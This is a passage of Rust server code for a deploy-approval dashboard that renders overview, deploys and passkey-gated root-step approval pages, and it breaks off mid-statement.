    let body = "<main><div class=\"house-head\"><div><h1 class=\"house-title\">Nothing is at this address.</h1></div></div><p class=\"intro house-sub\">The link may be old, or the build or deploy it named may have been cleared. <a href=\"/\">Back to the overview</a>.</p></main>";
    let wait = w.app.blocking(db::waiting_count).await.unwrap_or(0) as usize;
    (StatusCode::NOT_FOUND, page(mesh_nav(&w).await, "Not found", "", wait, &who(&h), body)).into_response()
}

// --- Pages ------------------------------------------------------------------------------------

async fn overview(State(w): State<Web>, h: HeaderMap) -> Response {
    let s = match snapshot(&w, 200).await {
        Ok(s) => s,
        Err(e) => return plain(StatusCode::INTERNAL_SERVER_ERROR, &format!("{e:#}")),
    };
    let wait = waiting(&s);
    let roots = waiting_roots(&s);
    let on_host = on_host_roots(&s);
    let looks = s.envs.iter().filter(|v| needs_a_look(v.last.as_ref().and_then(|d| d.outcome.as_deref()))).count();
    let look_line = match looks {
        0 => String::new(),
        1 => " One machine needs a look.".into(),
        n => format!(" {} machines need a look.", number_word(n)),
    };
    let count = |n: usize, one: &str, many: &str| if n == 1 { format!("one {one}") } else { format!("{} {many}", number_word(n).to_lowercase()) };
    let table = mesh_waiting(&w).await;
    let (deploys_n, roots_n, tables_n) = (wait.len(), roots.len() + on_host.len(), usize::from(table.is_some()));
    let parts: Vec<String> = [(deploys_n, "deploy", "deploys"), (roots_n, "root step", "root steps"), (tables_n, "mesh table", "mesh tables")]
        .iter()
        .filter(|(n, _, _)| *n > 0)
        .map(|(n, one, many)| count(*n, one, many))
        .collect();
    let what = match parts.as_slice() {
        [] => String::new(),
        [one] => one.clone(),
        [init @ .., last] => format!("{} and {last}", init.join(", ")),
    };
    let what = capital(&what);
    let verb = if deploys_n + roots_n + tables_n == 1 { "is" } else { "are" };
    let say = match deploys_n + roots_n + tables_n {
        0 if looks > 0 => format!("Nothing is waiting for you.{look_line}"),
        0 => "Nothing needs you. Everything is quiet.".to_string(),
        1 if looks == 0 => format!("{what} {verb} waiting for you. Everything else is quiet."),
        _ => format!("{what} {verb} waiting for you.{look_line}"),
    };
    // The first sentence carries the news.
    let (lead, rest) = say.split_once(". ").map(|(a, b)| (format!("{a}."), format!(" {b}"))).unwrap_or((say.clone(), String::new()));

    let keys: Vec<(String, PendingKey)> = {
        let p = w.pending_keys.lock().unwrap_or_else(|e| e.into_inner());
        p.iter().filter(|(_, v)| v.approval.is_none() && v.made.elapsed() < PENDING_KEY_TTL).map(|(k, v)| (k.clone(), v.clone())).collect()
    };
    // Each thing waiting is an island with what it is, who asked and when, and a Review
    // button; the first is the primary one (the signed-off mock).
    let mut needs = String::new();
    let mut item = |eyebrow: &str, title: &str, meta: &str, extra: &str, href: &str, button: &str| {
        let primary = if needs.is_empty() { " house-btn-primary" } else { "" };
        let eyebrow = if eyebrow.is_empty() { String::new() } else { format!("<div class=\"house-eyebrow house-eyebrow-top\">{eyebrow}</div>") };
        let _ = write!(
            needs,
            "<div class=\"house-island house-alert-island house-gate-island needs-item\"><div class=\"house-prose-block\">{eyebrow}<h2>{title}</h2><p>{meta}</p>{extra}</div><div class=\"house-actions\"><a class=\"house-btn{primary}\" href=\"{href}\">{button}</a></div></div>"
        );
    };
    for (id, k) in &keys {
        item(
            "New passkey",
            &format!("Add passkey {}", esc(&k.name)),
            &format!("Fingerprint {}, made at {}. Approve only if you just made it.", mono(&webauthn_reg::fingerprint(&k.pinned)), time(k.made_ms as i64)),
            "",
            &format!("/passkeys/p/{id}"),
            "Review passkey",
        );
    }
    for d in &wait {
        let env = s.envs.iter().find(|e| e.env.name == d.env).map(|e| &e.env);
        let (host, project) = env.map(|e| (capital(&e.host), e.project.clone())).unwrap_or_default();
        let hot =
            if d.hotfix { "<p class=\"gs-tags\"><span class=\"house-badge house-warn\">Hotfix: it goes through the machine's lock</span></p>".to_string() } else { String::new() };
        let newer = newer_tag(wait.iter().filter(|o| o.env == d.env && o.id > d.id).map(|o| o.id).max());
        item(
            &ident(d),
            &format!("Install {} {} → {}", esc(&project), mono(&d.release), esc(&host)),
            &format!("{} asked at {}.", esc(&asker(&d.requested_by, &w.cfg.approver)), time(d.created_ms)),
            &format!("{hot}{newer}"),
            &format!("/d/{}", d.id),
            &format!("Review deployment {}", d.id),
        );
    }
    for r in &roots {
        let host = esc(&capital(&r.host));
        item(
            &format!("Root step #{} · {}", r.id, esc(&r.project)),
            &format!("Run {} as root → {host}", mono(&r.script)),
            &format!(
                "{} asked at {}.{}{} It runs as root only once you type its code on {host}.",
                esc(&asker(&r.requested_by, &w.cfg.approver)),
                time(r.created_ms),
                r.why.as_deref().map(|w| format!(" Why: <bdi>{}</bdi>.", esc(w.trim_end_matches('.')))).unwrap_or_default(),
                match s.gates.get(&r.id) {
                    Some(db::AfterDeployment::Waiting(n, _)) => format!(" It waits for deployment {n} to deploy on {host}; approve it once that one has."),
                    Some(db::AfterDeployment::Ended(n, _)) => format!(" Deployment {n}, which it needed, didn't deploy, so it can only be rejected."),
                    _ => String::new(),
                }
            ),
            "",
            &format!("/r/{}", r.id),
            &format!("Review root step {}", r.id),
        );
    }
    for r in &on_host {
        let host = esc(&capital(&r.host));
        let until = gshank_statement::RootStep::parse(&r.statement).map(|s| time((s.not_after * 1000) as i64)).unwrap_or_default();
        item(
            &format!("Root step #{} · {}", r.id, esc(&r.project)),
            &format!("Run {} on {host}", mono(&r.script)),
            &format!("You approved it. Nothing runs until you run this on {host} itself and type the short code below there; it holds it until {until}."),
            // The code beside the line, inside this step's own card with its host named, so a step
            // waiting on another host can't lend its code (one click and a scroll less).
            // The same as the step's page shows, to the same signed-in approver, no-store; it goes
            // with the card once the step has run, been superseded or its window has closed.
            &format!(
                "{}<p class=\"m-8-0-0\" id=\"sc-{id}-l\">Short code for step #{id} on {host}:</p><code class=\"run-line short-code\" id=\"sc-{id}\" data-label=\"sc-{id}-l\">{}</code>",
                run_line(),
                esc(&gshank_receive::rootstep::short_code(&r.statement)),
                id = r.id
            ),
            &format!("/r/{}", r.id),
            &format!("Open root step {}", r.id),
        );
    }
    if let Some(t) = &table {
        item(
            &format!("Mesh request #{}", t.id),
            &format!("Approve mesh table {}", t.seq),
            &format!("The private mesh proposed a new list of machines at {}. It lapses 24 hours after that.", time(t.created_ms as i64)),
            "",
            &format!("/m/{}", t.id),
            &format!("Review mesh table {}", t.seq),
        );
    }
    let n = wait.len() + roots.len() + on_host.len() + keys.len() + tables_n;
    if n == 0 {
        needs.push_str("<div class=\"house-island needs-empty\"><span class=\"house-badge house-good\">Nothing needs you.</span></div>");
    }
    let now = time(now_ms() as i64);
    let head_badge =
        if n > 0 { format!("<span class=\"house-badge house-warn\">{n} waiting · {now}</span>") } else { format!("<span class=\"house-badge house-neutral\">{now}</span>") };
    let mut body = format!(
        "<main><div class=\"house-head\"><div><h1 class=\"house-title\">Overview</h1><p class=\"house-sub narration\"><strong>{}</strong>{}</p></div>{head_badge}</div>\
         <section aria-labelledby=\"needs-h\"><h2 class=\"house-eyebrow house-eyebrow-top\" id=\"needs-h\">Needs you · <span class=\"count\">{n}</span></h2>{needs}</section>",
        esc(&lead),
        esc(&rest)
    );

    let mut envs = String::new();
    if s.envs.is_empty() {
        envs.push_str("<p class=\"house-muted env-empty\">No machines yet. The owner adds them from the CLI.</p>");
    }
    for v in &s.envs {
        let env = &v.env;
        let host = capital(&env.host);
        let held = wait.iter().find(|d| d.env == env.name).copied();
        // After an attempt whose result is unclear, what is running isn't known here.
        let unclear = v.last.as_ref().is_some_and(|l| matches!(l.outcome.as_deref(), Some("rollback_failed" | "stuck" | "unknown")));
        let live = match (&v.live, unclear) {
            (_, true) => "<div>Not known</div><small class=\"house-muted\">Check the machine's status</small>".to_string(),
            (Some(l), _) => format!("<div class=\"mono\">{}</div><small class=\"house-muted\">live since {}</small>", esc(&l.release), time(l.finished_ms.unwrap_or(l.created_ms))),
            (None, _) => "<div class=\"house-muted\">None yet</div>".to_string(),
        };
        // The badge: whatever needs a look first, then what waits for you, then healthy; who
        // may deploy is its second word ("key": your passkey; "agents": no passkey).
        let gate = if env.gated { "key" } else { "agents" };
        let st = match &v.last {
            Some(l) if needs_a_look(l.outcome.as_deref()) || v.live.as_ref().map(|x| x.id) != Some(l.id) => {
                let when = time(l.finished_ms.unwrap_or(l.created_ms));
                format!(
                    "{}<div><small class=\"house-muted\">{} {}, {when}</small></div>",
                    outcome_status(l),
                    esc(&l.release),
                    esc(outcome_words(l.outcome.as_deref().unwrap_or("")))
                )
            }
            _ if held.is_some() => status("warn", "wait", &format!("Waiting · {gate}")),
            Some(_) => status("good", "good", &format!("Healthy · {gate}")),
            None => status("quiet", "wait", "Not deployed yet"),
        };
        let history: Vec<&db::Deployment> = s.deployments.iter().filter(|d| d.env == env.name).collect();
        let live_id = if unclear { None } else { v.live.as_ref().map(|l| l.id) };
        // A host with more than one env names the env, so the rows can be told apart.
        let _ = write!(
            envs,
            "<div class=\"house-machine-row env\"><div><strong>{}</strong> <span class=\"house-muted\">· {}</span><div class=\"mono house-muted\">{}</div></div><div class=\"env-live\">{live}</div>{}<div class=\"house-machine-status\">{st}</div></div>",
            esc(&host),
            esc(&env.project),
            esc(&env.name),
            timeline(&host, &history, live_id, held)
        );
    }
    if !s.envs.is_empty() {
        envs.push_str("<div class=\"house-legend\" aria-label=\"What the dots mean\"><span><span class=\"house-tl-dot live\"></span>Live now</span><span><span class=\"house-tl-dot\"></span>Deployed earlier</span><span><span class=\"house-tl-dot bad\"></span>Unhealthy or stopped</span><span><span class=\"house-tl-dot wait\"></span>Waiting for you</span></div>");
    }
    body.push_str(&listed("env-h", "Machines · what is live where", &envs));

    let builds = rows(s.builds.iter().take(5).map(build_row), "No builds yet.");
    let deploys = rows(s.deployments.iter().filter(|d| d.state != "waiting_approval").take(5).map(|d| deploy_row(d, &s.envs, &w.cfg.approver)), "No deploys yet.");
    let _ = write!(
        body,
        "<div class=\"gs-cols\">{}{}</div>",
        listed("builds-h", "Recent builds · <a href=\"/builds\">all builds</a>", &builds),
        listed("deploys-h", "Recent deploys · <a href=\"/deploys\">all deploys</a>", &deploys)
    );
    // A static line: on a phone the menu's Locks is enough, and the overview stays short.
    body.push_str(&listed(
        "locks-h",
        "Locks",
        "<div class=\"house-feed-row\"><span><span class=\"house-badge house-neutral\">Kept on each machine</span> <span class=\"house-muted\">Each machine keeps its own locks and freezes.</span></span><a class=\"house-link\" href=\"/locks\">See them, or set one</a></div>",
    ));
    body.push_str("</main>");
    page(mesh_nav(&w).await, "Overview", "overview", waiting_n(&s), &who(&h), &body).into_response()
}

#[derive(Deserialize)]
struct ProjectQuery {
    project: Option<String>,
}

/// The project a Builds or Deploys page is cut to: `?project=` when it names a known project,
/// else none (every project). Returns it with every project's name, for the filter.
async fn project_filter(w: &Web, q: &ProjectQuery) -> anyhow::Result<(Option<String>, Vec<String>)> {
    let names: Vec<String> = w.app.blocking(|c| Ok(db::projects(c)?.into_iter().map(|p| p.name).collect())).await?;
    let pick = q.project.as_deref().filter(|p| !p.is_empty()).and_then(|p| names.iter().find(|n| n.as_str() == p)).cloned();
    Ok((pick, names))
}

/// The project filter at the top of Builds and Deploys: a plain GET form, so it works without
/// script; app.js sends it as soon as a project is picked.
fn filter_form(action: &str, pick: Option<&str>, names: &[String]) -> String {
    let mut o = format!("<option value=\"\"{}>All projects</option>", if pick.is_none() { " selected" } else { "" });
    for n in names {
        let _ = write!(o, "<option value=\"{0}\"{1}>{0}</option>", esc(n), if pick == Some(n.as_str()) { " selected" } else { "" });
    }
    format!(
        "<form class=\"gs-filter\" method=\"get\" action=\"{action}\"><label class=\"for\" for=\"project-filter\">Project</label><span class=\"house-drop\"><select id=\"project-filter\" class=\"house-select\" name=\"project\">{o}</select></span><button class=\"house-btn\" type=\"submit\">Show</button></form>"
    )
}

async fn deploys_page(State(w): State<Web>, h: HeaderMap, Query(q): Query<ProjectQuery>) -> Response {
    let (pick, names) = match project_filter(&w, &q).await {
        Ok(f) => f,
        Err(e) => return plain(StatusCode::INTERNAL_SERVER_ERROR, &format!("{e:#}")),
    };
    let s = match snapshot_of(&w, 100, pick.clone()).await {
        Ok(s) => s,
        Err(e) => return plain(StatusCode::INTERNAL_SERVER_ERROR, &format!("{e:#}")),
    };
    // The nav's badge counts everything waiting, whatever the page is cut to.
    let all_waiting = match &pick {
        None => waiting_n(&s),
        Some(_) => match snapshot(&w, 100).await {
            Ok(a) => waiting_n(&a),
            Err(e) => return plain(StatusCode::INTERNAL_SERVER_ERROR, &format!("{e:#}")),
        },
    };
    let wait = waiting(&s);
    let roots = waiting_roots(&s);
    let on_host = on_host_roots(&s);
    let n = wait.len() + roots.len() + on_host.len();
    let badge = if n > 0 { format!("<span class=\"house-badge house-warn\">{n} waiting</span>") } else { String::new() };
    let sub = match &pick {
        Some(p) => format!("{}'s deploys, newest request first · <a class=\"house-link\" href=\"/deploys\">all projects</a>", esc(p)),
        None => "Newest request first".to_string(),
    };
    let mut body = format!("<main><div class=\"house-head\"><div><h1 class=\"house-title\">Deploys</h1><p class=\"house-sub\">{sub}</p></div>{badge}</div>");
    body.push_str(&filter_form("/deploys", pick.as_deref(), &names));
    if n > 0 {
        let items = roots.iter().chain(on_host.iter()).copied().map(|r| root_row(r, &w.cfg.approver)).chain(wait.iter().map(|d| deploy_row(d, &s.envs, &w.cfg.approver)));
        body.push_str(&listed("wait-h", &format!("Waiting for you · <span class=\"count\">{n}</span>"), &rows(items, "")));
    }
    body.push_str(&listed(
        "hist-h",
        "History",
        &rows(
            s.deployments.iter().filter(|d| d.state != "waiting_approval").map(|d| deploy_row(d, &s.envs, &w.cfg.approver)),
            &match &pick {
                Some(p) => format!("No deploys of {} yet.", esc(p)),
                None => "No deploys yet.".to_string(),
            },
        ),
    ));
    let now = now_ms();
    let past = |r: &&db::RootStep| r.state != "waiting_approval" && !r.waits_on_host(now);
    if s.roots.iter().any(|r| past(&r)) {
        body.push_str(&listed("roots-h", "Root steps · scripts run as root on a host", &rows(s.roots.iter().filter(past).map(|r| root_row(r, &w.cfg.approver)), "")));
    }
    body.push_str("</main>");
    page(mesh_nav(&w).await, "Deploys", "deploys", all_waiting, &who(&h), &body).into_response()
}

// --- Root steps (docs/root-step.md) ------------------------------------------------

/// `owner/name` of a GitHub repo, in the spellings the server takes.
fn github_path(repo: &str) -> Option<String> {
    let path = repo.strip_prefix("git@github.com:").or_else(|| repo.strip_prefix("https://github.com/"))?.trim_end_matches(".git");
    let ok = path.split('/').count() == 2 && path.bytes().all(|b| b.is_ascii_alphanumeric() || b"-_./".contains(&b));
    ok.then(|| path.to_string())
}

/// What the passkey signs to reject root step `r`: never a statement any machine takes.
fn root_reject_text(r: &db::RootStep) -> String {
    format!("greenshank-reject/1\nrootstep={}\nstatement={}\n", r.id, hex(&Sha256::digest(r.statement.as_bytes())))
}

/// The link to what changed in a root step's commit since the last step of the same script
/// sent to its host, or to the whole script on a first run; `None` for a repo not on GitHub.
fn root_step_link(repo: &str, last: Option<&str>, st: &gshank_statement::RootStep) -> Option<String> {
    let p = github_path(repo)?;
    Some(match last {
        Some(l) if l != st.commit => format!("https://github.com/{p}/compare/{l}...{}", st.commit),
        Some(_) => format!("https://github.com/{p}/commit/{}", st.commit),
        None => format!("https://github.com/{p}/blob/{}/{}", st.commit, st.script),
    })
}

/// A root step's state as an icon and a word.
fn root_status(r: &db::RootStep) -> String {
    match (r.state.as_str(), r.outcome.as_deref()) {
        ("waiting_approval", _) => status("warn", "wait", "Waiting for you"),
        ("sending", _) => status("quiet", "wait", "Sending"),
        (_, Some("root_step_waiting" | "unknown")) if r.done_ms.is_some() => match r.host_ending.as_deref() {
            Some("failed") => status("bad", "bad", &format!("Failed on {}", capital(&r.host))),
            Some("declined") => status("quiet", "good", &format!("Declined on {}: nothing ran", capital(&r.host))),
            _ => status("good", "good", &format!("Run on {}", capital(&r.host))),
        },
        (_, Some("root_step_waiting" | "unknown")) if r.replaced_by.is_some() => {
            status("quiet", "good", &format!("No longer waiting on {}: step {} came after", capital(&r.host), r.replaced_by.unwrap_or_default()))
        }
        (_, Some("root_step_waiting")) if r.waits_on_host(now_ms()) => status("warn", "wait", &format!("Waiting for you on {}", capital(&r.host))),
        (_, Some("root_step_waiting")) => status("quiet", "wait", &format!("Sent to {}; its window has closed", capital(&r.host))),
        (_, Some("rejected")) => status("quiet", "bad", "Rejected"),
        (_, Some("expired")) => status("quiet", "wait", "Expired"),
        (_, Some("withdrawn")) => status("quiet", "bad", "Withdrawn by whoever asked for it"),
        (_, Some("closed")) => status("quiet", "bad", "Closed: what it needed never deployed"),
        (_, Some("not_sent")) => status("quiet", "bad", "Not sent"),
        (_, Some("refused")) => status("bad", "bad", "Refused"),
        _ => status("warn", "wait", "Outcome unknown"),
    }
}

/// A root step in a list (Deploys): what runs where, who asked or decided, and when.
fn root_row(r: &db::RootStep, approver: &str) -> String {
    let by = match r.decided_by.as_deref() {
        Some(_) if r.outcome.as_deref() == Some("rejected") => "Rejected by you with passkey".to_string(),
        Some(_) => "Approved by you with passkey".to_string(),
        None if r.requested_by == approver => "By you".to_string(),
        None => format!("By an agent ({})", r.requested_by),
    };
    let mut small = format!("{} · {}", esc(&r.project), esc(&by));
    if let Some(m) = r.done_note.as_deref().or(r.message.as_deref()).filter(|m| !m.is_empty()) {
        let _ = write!(small, " · {}", esc(&m.chars().take(140).collect::<String>()));
    }
    format!(
        "<li class=\"go gs-row\"><span>{}</span><span class=\"what\"><a href=\"/r/{}\">Run {} as root on {}</a><small>{small}</small></span><span class=\"gs-when\">{}</span></li>",
        root_status(r),
        r.id,
        mono(&r.script),
        esc(&capital(&r.host)),
        time(r.finished_ms.unwrap_or(r.created_ms))
    )
}

/// The facts of a root step, from the statement the approver signs when it can be read: what
/// runs, where, at which commit, what changed, and the short code the host shows too.
fn root_facts(r: &db::RootStep, st: Option<&gshank_statement::RootStep>, repo: &str, last: Option<&str>, class: &str) -> String {
    let (project, host, commit, script, args) = match st {
        Some(s) => (s.project.clone(), s.host.clone(), s.commit.clone(), s.script.clone(), s.args.join(" ")),
        None => (r.project.clone(), r.host.clone(), r.commit.clone(), r.script.clone(), r.args.clone()),
    };
    let host = capital(&host);
    let short = |c: &str| c.chars().take(12).collect::<String>();
    let commit_html = match github_path(repo) {
        Some(p) if st.is_some() => format!("<a href=\"{}\">{}</a>", esc(&format!("https://github.com/{p}/commit/{commit}")), mono(&short(&commit))),
        _ => mono(&short(&commit)),
    };
    let link = st.and_then(|s| root_step_link(repo, last, s));
    let a = |text: &str| match &link {
        Some(l) => format!("<a href=\"{}\">{text}</a>", esc(l)),
        None => text.to_string(),
    };
    let changes = match last {
        Some(l) if l != commit => format!("{}, the last time this script was sent to {}", a(&format!("What changed since {}", mono(&short(l)))), esc(&host)),
        Some(_) => format!("{} as the last time this script was sent to {}", a("The same commit"), esc(&host)),
        None => format!("{}: the first time this script is sent to {}", a("The whole script"), esc(&host)),
    };
    let changes = if link.is_none() && st.is_some() { format!("{changes} <span class=\"muted\">(not on GitHub, so no link)</span>") } else { changes };
    let args = if args.is_empty() { "<span class=\"muted\">None</span>".to_string() } else { mono(&args) };
    let li = |k: &str, v: &str| format!("<li><span class=\"muted\">{k}</span><span>{v}</span></li>");
    format!(
        "<section class=\"panel{class}\" aria-labelledby=\"step-h\"><div class=\"panel-head\"><h2 id=\"step-h\">What runs as root</h2></div><div class=\"panel-body\"><ul class=\"facts root-facts\">{}{}{}{}{}{}{}</ul></div></section>",
        li("Project", &esc(&project)),
        li("Host", &esc(&host)),
        li("Script", &mono(&script)),
        li("Arguments", &args),
        li("Commit", &commit_html),
        li("Changes", &changes),
        li(
            "Short code",
            // A run-line, so app.js gives it a Copy button like the commands.
            &format!(
                "<span class=\"muted\">You type it on {} to run the step; it runs nothing until you do.</span><code class=\"run-line short-code\">{}</code>",
                esc(&host),
                esc(&gshank_receive::rootstep::short_code(&r.statement))
            )
        ),
    )
}

/// The approval page for a root step (design/directions/root-step.html): what runs as
/// root, then the decision. On a phone the step comes first, then the window and what
/// happens after, then Approve pinned at the foot.
async fn root_step_page(State(w): State<Web>, h: HeaderMap, UrlPath(id): UrlPath<i64>) -> Response {
    let found = w
        .app
        .blocking(move |c| {
            db::expire_root_steps(c, now_ms(), crate::api::root_step_expiry_ms())?;
            let Some(r) = db::root_steps(c, Some(id), 1)?.into_iter().next() else { return Ok(None) };
            let repo = db::project(c, &r.project)?.map(|p| p.repo).unwrap_or_default();
            let last = db::last_root_commit(c, &r.project, &r.host, &r.script, r.id)?;
            let gate = db::root_step_gate(c, &r)?;
            Ok(Some((r, repo, last, db::passkeys(c)?, db::waiting_count(c)? as usize, gate)))
        })
        .await;
    let (r, repo, last, keys, wait_n, gate) = match found {
        Ok(Some(x)) => x,
        Ok(None) => return plain(StatusCode::NOT_FOUND, "No such root step."),
        Err(e) => return plain(StatusCode::INTERNAL_SERVER_ERROR, &format!("{e:#}")),
    };
    let st = gshank_statement::RootStep::parse(&r.statement).ok();
    let (host, script, project) = match &st {
        Some(s) => (capital(&s.host), s.script.clone(), s.project.clone()),
        None => (capital(&r.host), r.script.clone(), r.project.clone()),
    };
    let mut body = format!("<main>{}", crumbs("/deploys", "Deploys", &format!("Root step {id}")));
    let unreadable = if st.is_none() {
        "<div class=\"warn-box\">This step's statement can't be read, so it can't be approved. What is shown is the server's record, not a statement. Reject it, and ask for the step again.</div>"
    } else {
        ""
    };
    let stmt = |summary: &str, extra: &str| {
        format!(
            "<details class=\"stmt\"><summary><svg class=\"i chev\" aria-hidden=\"true\"><use href=\"#i-chev\"/></svg>{summary}</summary>{extra}<pre>{}</pre></details>",
            esc(&r.statement)
        )
    };

    if r.state != "waiting_approval" {
        // A step that has run says so first, and when; the host's old "waiting for you" line would mislead.
        let said = match r.done_ms {
            // The host's own record of how it ended.
            Some(_) if r.done_by.as_deref().is_some_and(|b| b.starts_with("host:")) => {
                let what = match r.host_ending.as_deref() {
                    Some("failed") => "<strong>It failed.</strong> It ran on {h} and exited with an error. Running it again needs a new approval.",
                    Some("declined") => "<strong>Declined.</strong> It was shown on {h} and nothing ran. To run it, the project asks again.",
                    _ => "<strong>Done.</strong> It ran on {h}.",
                }
                .replace("{h}", &esc(&host));
                let note = r.done_note.as_deref().filter(|n| !n.is_empty()).map(|n| format!("<p class=\"done-note\">{}</p>", esc(n))).unwrap_or_default();
                format!("<p class=\"done-line\">{what} {} reported it itself.</p>{note}", esc(&host))
            }
            Some(at) => {
                let who = match r.done_by.as_deref() {
                    Some(b) if b.starts_with("web:") => "You marked it as run".to_string(),
                    Some(b) => format!("{} closed it as run", esc(b)),
                    None => "Marked as run".to_string(),
                };
                let note = r.done_note.as_deref().filter(|n| !n.is_empty()).map(|n| format!("<p class=\"done-note\">{}</p>", esc(n))).unwrap_or_default();
                format!("<p class=\"done-line\"><strong>Done.</strong> It ran on {}. {who} at {}.</p>{note}", esc(&host), time(at))
            }
            None => format!("<p class=\"done-note\">{}</p>", esc(r.message.as_deref().unwrap_or(""))),
        };
        let _ = write!(
            body,
            "<div class=\"ap-head\">{}<h1>Run {} as root on {}</h1>{}{}{said}",
            ap_for(&project),
            mono(&script),
            esc(&host),
            root_status(&r),
            says(&project, r.why.as_deref())
        );
        if r.waits_on_host(now_ms()) {
            // A host that reports how its steps end closes this one itself within a minute or so;
            // the button is only for a host that hasn't reported in three minutes (auth, 30 Dec).
            // Folded away there, not gone: a step its host leaves at `shown` (a closed terminal, a
            // reboot during the run, a record it couldn't write) never closes itself.
            let after = if crate::worker::reports_endings(&r.host, now_ms()) {
                format!(
                    "<p class=\"muted m-8-0-0\">{h} reports by itself when the step has run or failed: reload this page a minute or so later to see it.</p><details class=\"m-8-0-0\"><summary>Ran it, and this page doesn't say so?</summary>{}</details>",
                    done_form(id, &host),
                    h = esc(&host)
                )
            } else {
                format!(
                    "<p class=\"muted m-8-0-0\">{h} hasn't reported how its steps end in the last 3 minutes, so this page may not learn that it ran. Press this once it has:</p>{}",
                    done_form(id, &host),
                    h = esc(&host)
                )
            };
            let _ = write!(
                body,
                "<div class=\"block\"><p>Nothing has run yet. On {h} itself, run this, read what it shows, and type the short code from this page there:</p>{}{after}</div>",
                run_line(),
                h = esc(&host)
            );
        }
        body.push_str(unreadable);
        body.push_str("</div><div class=\"stack\">");
        body.push_str(&root_facts(&r, st.as_ref(), &repo, last.as_deref(), ""));
        if let (Some(s), Some("root_step_waiting")) = (&st, r.outcome.as_deref()) {
            let c = root_script(&w, &r, s, &repo, last.as_deref()).await;
            body.push_str(&root_script_html(&c, s, last.as_deref(), root_step_link(&repo, last.as_deref(), s), ""));
        }
        let _ = write!(body, "<div class=\"panel folds\">{}</div></div></main>", stmt("The statement", ""));
        return page(mesh_nav(&w).await, &format!("Root step {id}"), "deploys", wait_n, &who(&h), &body).into_response();
    }

    let _ = write!(
        body,
        "<div class=\"ap-head\">{}<h1>Run {} as root on {}</h1>{}{}<p>{} asked for this at {}. Root step #{id} for {}.</p>{unreadable}</div>",
        ap_for(&project),
        mono(&script),
        esc(&host),
        match &gate {
            db::AfterDeployment::Ready => status("warn", "wait", "Waiting for you"),
            db::AfterDeployment::Waiting(n, _) => status("quiet", "wait", &format!("Waits for deployment {n}")),
            db::AfterDeployment::Ended(n, _) => status("bad", "bad", &format!("Deployment {n} didn't deploy")),
        },
        says(&project, r.why.as_deref()),
        esc(&asker(&r.requested_by, &w.cfg.approver)),
        time(r.created_ms),
        esc(&project)
    );
    // The decision comes first, under the head: the tick when the script can't all be
    // shown, then Approve and Reject. The script and its facts follow, to read as far as wanted.
    // A phone shows the rest in the o1..o2 order: what runs as root, then the window and what
    // happens after.
    let mut main = String::from("<div class=\"ap-grid\"><div class=\"ap-main\">");
    main.push_str(&root_facts(&r, st.as_ref(), &repo, last.as_deref(), " o1"));
    let mut ack_needed = false;
    if let Some(s) = &st {
        let c = root_script(&w, &r, s, &repo, last.as_deref()).await;
        main.push_str(&root_script_html(&c, s, last.as_deref(), root_step_link(&repo, last.as_deref(), s), " o1"));
        ack_needed = needs_ack(&c) && !keys.is_empty();
    }
    let mut decide = String::from("<section class=\"decide\" aria-label=\"Decision\">");
    // No tick while there is nothing to approve yet (a deployment it waits for).
    if ack_needed && matches!(gate, db::AfterDeployment::Ready) {
        decide.push_str(
            "<label class=\"ack\" for=\"ack\"><input type=\"checkbox\" id=\"ack\"> I accept this script on its summary and its review, without reading all of it</label>",
        );
    }
    main.push_str("</div><aside class=\"ap-side\" aria-label=\"Before approving\">");
    let body_before = std::mem::replace(&mut body, main);
    let not_after = st.as_ref().map(|s| (s.not_after * 1000) as i64);
    let window = match not_after {
        Some(to) => {
            let (from, now) = (r.created_ms, now_ms() as i64);
            let used = if to > from { ((now - from) * 100 / (to - from)).clamp(0, 100) } else { 100 };
            format!(
                "<section class=\"sum-sec\"><h2>Approval window</h2><div class=\"sum-line\"><svg class=\"i warn\" aria-hidden=\"true\"><use href=\"#i-wait\"/></svg><span>Closes at {}</span></div><svg class=\"window-bar\" viewBox=\"0 0 100 6\" preserveAspectRatio=\"none\" aria-hidden=\"true\"><rect class=\"rest\" width=\"100\" height=\"6\"/><rect class=\"used\" width=\"{used}\" height=\"6\"/></svg><div class=\"window-scale\"><span>Asked {}</span><span>Closes</span></div></section>",
                time(to),
                time(from)
            )
        }
        None => String::new(),
    };
    let shown = if st.is_some() {
        stmt("Show the exact statement", &format!("<p>Your passkey signs exactly this text. {} checks it line by line before running anything.</p>", esc(&host)))
    } else {
        String::new()
    };
    let _ = write!(
        body,
        "<section class=\"panel side-panel o2\">{window}<section class=\"sum-sec\"><h2>After approving</h2><p>Greenshank sends the step and its commit to {h}. Nothing runs yet.</p><p>On {h} itself you run <span class=\"mono\">sudo gshank-apply-root run</span>. {h} checks your passkey against its own root keys, shows what changed, and runs the script once when you type the short code from this page there.</p></section>{shown}</section>",
        h = esc(&host)
    );

    let creds: Vec<String> = keys.iter().map(|k| k.credential_id.clone()).collect();
    let common = format!(
        "id=\"actions\" data-reject-challenge=\"{}\" data-rpid=\"{}\" data-host=\"{}\" data-creds=\"{}\" data-approve-url=\"/r/{id}/approve\" data-reject-url=\"/r/{id}/reject\" data-state-url=\"/r/{id}/state\" data-ok-outcome=\"root_step_waiting\"",
        passkey::challenge_for(&root_reject_text(&r)),
        esc(&w.rp_id),
        esc(&host),
        esc(&creds.join(","))
    );
    let reject_btn = "<div class=\"row\"><button class=\"house-btn\" id=\"rejectBtn\">Reject</button></div>";
    let live_region = "<div class=\"expires\" id=\"expires\" aria-live=\"polite\">";
    // No approve button until the deployment it waits for has deployed; the reject stays.
    let gate_words = match &gate {
        db::AfterDeployment::Ready => None,
        db::AfterDeployment::Waiting(n, _) => {
            Some(format!("<p>It needs <a href=\"/d/{n}\">deployment {n}</a> live on {h} first. Once that says Deployed, reload this page to approve.</p>", h = esc(&host)))
        }
        db::AfterDeployment::Ended(n, o) => {
            Some(format!("<p><a href=\"/d/{n}\">Deployment {n}</a> ended {}, so this step can't be approved. Reject it; the project asks again.</p>", esc(outcome_words(o))))
        }
    };
    match (not_after, keys.is_empty()) {
        _ if gate_words.is_some() => {
            let _ = write!(decide, "<div class=\"actions panel unpinned\" {common}><div id=\"actBody\" tabindex=\"-1\">{}</div>{reject_btn}{live_region}</div></div>", gate_words.unwrap_or_default());
        }
        (_, true) => decide.push_str(
            "<div class=\"warn-box\">No passkey is registered yet. <a href=\"/passkeys\">Register one</a>; it counts for root steps only once it is added to the host's root keys, on the host itself, never from this page.</div>",
        ),
        (Some(to), false) => {
            let disabled = if ack_needed { " disabled" } else { "" };
            let _ = write!(
                decide,
